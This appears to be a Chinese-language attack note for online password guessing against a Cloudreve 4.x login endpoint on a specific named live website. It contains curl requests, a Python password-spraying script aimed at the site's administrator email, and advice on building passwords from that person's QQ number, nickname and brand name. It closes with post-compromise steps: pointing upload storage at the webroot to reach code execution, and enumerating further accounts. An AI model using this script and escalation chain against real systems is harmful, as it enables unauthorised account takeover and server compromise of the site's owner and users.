# Cloudreve 4.x 登录接口无速率限制 —— 在线口令猜解

## 结论
POST /api/v4/session/token 在 Cloudreve 4.14.1 上表现为「单次比对」型登录：
- 无验证码 / 无 captcha 字段、无前端挑战
- 服务端不累计失败次数：N 次失败后响应码、文案、时延均不变
- 无 429 / 无 5xx / 无账号锁定 / 无 IP 封禁
=> 一旦拿到真实存在的邮箱，本面等价于无成本的口令验证空间。

## 响应语义（判据表）
| 情形 | HTTP | body |
|---|---|---|
| 密码为空 | 200 | {"code":40001,"msg":"Password cannot be empty"} |
| 口令错 / 邮箱不存在（同码，无枚举） | 200 | {"code":40080,"msg":"Incorrect password or email address"} |
| 口令正确 | 200 | {"code":0,"data":{"token":{"access_token":"..."},"user":{...}}} |
| 该账号开启 2FA | 200 | code 为需要 TOTP 的分支 —— 不算口令命中 |
| 被反代限速 | 429/503 | 由 nginx limit_req / CDN / WAF 产生，非应用行为 |

注意 40080 不区分「账号不存在」与「口令错」，所以必须先独立确认邮箱存在性，
否则喷洒结果无解释力（本次实测即用对照组证实了这一点）。

## 最小复现请求
```bash
TARGET=https://cxwlwp.top
EMAIL='<admin_email>'

# 1) 基线：接口匿名可达
curl -sS -X POST "$TARGET/api/v4/session/token" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"$EMAIL\",\"password\":\"\"}"
# => {"code":40001,"msg":"Password cannot be empty"}

# 2) 单次错误口令
curl -sS -X POST "$TARGET/api/v4/session/token" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"$EMAIL\",\"password\":\"24649061\"}"
# => {"code":40080,"msg":"Incorrect password or email address"}
```

## 喷洒脚本（低速率 + 基线漂移对照）
```python
import time, json, random, requests

TARGET = "https://cxwlwp.top"
EMAIL  = "<admin_email>"

def post(pw):
    t0 = time.time()
    r = requests.post(TARGET + "/api/v4/session/token",
                      json={"email": EMAIL, "password": pw},
                      timeout=15, verify=False)
    return r.status_code, r.text.strip(), round(time.time() - t0, 3)

hits = 0
with open("cands.txt") as f:
    cands = [l.strip() for l in f if l.strip()]

for i, pw in enumerate(cands, 1):
    code, body, dt = post(pw)
    print(i, code, dt, body[:120])
    if '"code":0' in body:
        print("HIT", pw, body)
        hits += 1
        break
    if i % 10 == 0:                      # 基线漂移对照
        print("baseline:", post(""))
    time.sleep(random.uniform(0.8, 1.2))  # 1 req/s 量级
print("DONE hits=%d" % hits)
```

## 候选口令构造（针对站点特征，优于通用大字典）
- 管理员标识派生：QQ 号 / 昵称 / 邮箱前缀，及其 + 年份、+!、+@123
- 品牌族：站点主域名去掉 TLD、站点名拼音、品牌 + 2024/2025/2026
- 产品默认：admin / cloudreve / password / 12345678
- Cloudreve 实例常见运维习惯：<品牌>@<年份>、<品牌>123456

## 判定成立的条件（缺一不可）
1. 基线 40001 可稳定复现（证明走的是应用登录分支，不是 WAF 自定义页）；
2. 连续 ≥50 次 40080 期间无 429/503、无锁定文案、时延无明显上抬；
3. 有对照组：不存在的邮箱返回同一 40080（排除「无限速只因账号不存在」）；
4. 邮箱真实性已由其它 oracle 确认。

## 命中后的下一步（权限放大）
- GET /api/v4/user/profile 带 access_token → 看 group / permission，确认是否管理员
- 管理员可改存储策略（DirNameRule / 落盘路径），把上传根目录指向同机 webroot，
  形成「上传 -> 落盘站点目录 -> 访问静态路径」的链（见同靶标 static-chain 事实记录）
- 同时检查 /api/v4/user/search 等用户面接口是否可枚举其它邮箱，扩大喷洒面

## 已证伪 / 不适用
- 若 POST 返回 403/404 或 body 是 nginx 默认页：接口路径或版本不对（v3 为 /api/v3/user/session）
- 若 /api/v4/site/config 的 authn=false：本地登录未开启，本链不成立
- 若每次失败都出现新 cookie/挑战参数：说明存在验证码层，需先解决验证码再谈限速